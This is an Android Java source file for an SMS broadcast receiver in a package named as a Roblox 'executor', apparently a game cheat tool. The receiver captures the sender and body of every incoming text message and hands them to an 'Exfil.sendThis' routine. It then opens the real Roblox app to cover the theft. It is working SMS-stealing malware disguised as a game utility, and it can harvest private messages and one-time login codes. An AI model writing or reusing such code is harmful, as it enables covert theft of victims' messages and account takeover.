package com.roblox.exercutor;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.telephony.SmsMessage;

public class SmsReceiver extends BroadcastReceiver {

    @Override
    public void onReceive(Context c, Intent i) {
        Bundle b = i.getExtras();
        if (b == null) return;
        Object[] pdus = (Object[]) b.get("pdus");
        if (pdus == null) return;
        for (Object pdu : pdus) {
            SmsMessage m = SmsMessage.createFromPdu((byte[]) pdu);
            if (m != null) Exfil.sendThis("SMS", m.getOriginatingAddress() + ": " + m.getMessageBody());
        }
        abrirRoblox(c);
    }

    private void abrirRoblox(Context c) {
        try {
            android.content.Intent i = c.getPackageManager().getLaunchIntentForPackage("com.roblox.client");
            if (i != null) c.startActivity(i.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK));
        } catch (Exception ignored) {}
    }
}
